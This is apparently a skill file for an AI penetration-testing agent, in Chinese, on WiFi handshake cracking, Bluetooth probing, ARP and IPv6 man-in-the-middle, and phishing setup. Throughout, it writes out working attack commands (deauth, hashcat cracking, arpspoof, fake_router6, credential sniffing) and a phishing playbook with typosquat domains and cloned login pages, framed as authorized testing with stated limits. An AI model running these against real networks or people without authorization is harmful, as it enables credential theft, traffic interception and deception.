---
name: wireless-and-social-engineering
description: 无线与人员面——需物理临近（WiFi/蓝牙/内网 MITM）或人员交互（钓鱼/邮件伪造）时用：握手包、BLE、ARP/IPv6 劫持、邮件基建。
category: tradecraft
layer: technique
tags: [wifi, bluetooth, mitm, arp, ipv6, phishing, social-engineering, email]
---

# 技能：无线、内网中间人与人员面

> **加载判据**：这是**边缘面**技能，两类场景才加载：①有物理/无线接入条件（或已在内网可做二层劫持）；②任务允许人员交互（钓鱼/社工）。
## 一、WiFi

```bash
# 准备：支持监听模式的网卡（AWUS036NHA/ACH 一类）
sudo airmon-ng start wlan0            # 生成 wlan0mon
sudo airodump-ng wlan0mon              # 扫 AP 与客户端

# 抓 WPA 握手（针对已授权的目标 AP）
sudo airodump-ng -c <ch> --bssid <ap-mac> -w cap wlan0mon
sudo aireplay-ng -0 3 -a <ap-mac> -c <client-mac> wlan0mon   # 强制重连以催出握手

# 破解
hcxpcapngtool -o hash.hc22000 cap-01.cap
hashcat -m 22000 hash.hc22000 /usr/share/wordlists/rockyou.txt
```

- **判据**：`hashcat` 跑出明文且能用它连上 AP，才算弱口令成立；只抓到握手包不等于漏洞。
- WPS 开启：`wash -i wlan0mon` 找 `WPS:1.0` → `reaver`（限速，别把 AP 打挂）
- 企业网（WPA-Enterprise）：抓 EAP 交换 → `asleap`/`eaphammer` 做 evil twin 收凭据；属高干扰动作

## 二、蓝牙 / BLE

```bash
sudo hcitool lescan                      # 扫 BLE 设备
sudo gatttool -b <mac> -I                # 交互式：> connect / primary / characteristics
bettercap -iface hci0                    # UI 里 ble.recon on
```

- **判据**：能连上并读到 GATT 里的敏感值（锁状态、配置、token）即"未授权可读写"；能写控制特征（开锁/改配置）才是高危
- 加密链路需要 nRF Sniffer/Ubertooth 抓包再解；不要在没有硬件时硬编流程

## 三、内网二层（已在内网才做）

```bash
# ARP 欺骗（双向）：先开转发，否则断网立刻被发现
sudo sysctl -w net.ipv4.ip_forward=1
sudo bettercap -iface eth0 -eval "set arp.spoof.targets <victim>; arp.spoof on; net.sniff on"
# 或 arpspoof 双向
sudo arpspoof -i eth0 -t <victim> <gateway>
sudo arpspoof -i eth0 -t <gateway> <victim>
```

```bash
# IPv6 RA 欺骗：让内网机器把攻击者当默认网关（比 ARP 更少被查）
sudo atk6-fake_router6 eth0 <prefix>
# THC-IPv6 全家桶：parasite6 / fake_advertise6 / smurf6
```

- 抓明文凭据：`ettercap -Tq -i eth0`，或 Wireshark 过滤 `http.authorization || ftp || telnet`
- HTTPS 劫持需要证书，不能"顺手"降级；`sslstrip` 只在 HTTP 站点有意义，现代站点基本无效
- **判据**：能在受害流量里读到明文凭据（账号/口令/token）才成立；只看到流量经过不算

## 四、钓鱼与邮件伪造（需授权）

```text
基建三件套：
1. 相似域名（typosquat：examp1e.com、example-security.com），境外注册商 + 隐私保护
2. 邮件服务：自建 Postfix 或商用 SMTP，必须配 SPF + DKIM + DMARC（否则进垃圾箱）
3. 落地页：克隆登录页只收集凭据，**不做二次动作**；页面要有明确的测试标识
```

```bash
# 检查目标域名的邮件防护强度（决定能不能伪造）
dig TXT example.com | grep -i spf
dig TXT _dmarc.example.com
dig TXT selector._domainkey.example.com
# 无 SPF / p=none → 伪造成功率高；p=reject 时改用相似域投递
```

社工的实质是** pretext 四要素**：身份（IT/供应商/领导/HR）、事由（系统升级/发票/紧急审批）、紧迫性、可信细节（真实姓名、工号、内部系统名——从 OSINT 拿）。

**红线**：不投递恶意附件、不诱导执行、不收集与任务无关的个人信息；所有投递对象与内容需事先经人工批准，并在报告里写清范围与撤回方式。

## 记录与误判

- 无线/二层的结论要写清**物理位置与时间窗**（同一 AP 在不同时间是不同环境）
- 抓到的握手包/凭据要脱敏后入证据，不要把明文口令写进报告正文
- 钓鱼类结果一律标 `需人工确认`，不作为 finding 直接上报：它证明的是"人可以被打动"，不是系统漏洞
- 中间人测试后**恢复网络**（关转发、停 spoof），否则目标会持续断网并追查

## 相关技能

- 网络协议与二层基础：`../network-protocol-attacks/SKILL.md`
- 隧道与跳板（拿到内网后的下一步）：`../tunneling-and-pivoting/SKILL.md`
- 邮件头注入与伪造技术细节：`../email-header-injection/SKILL.md`
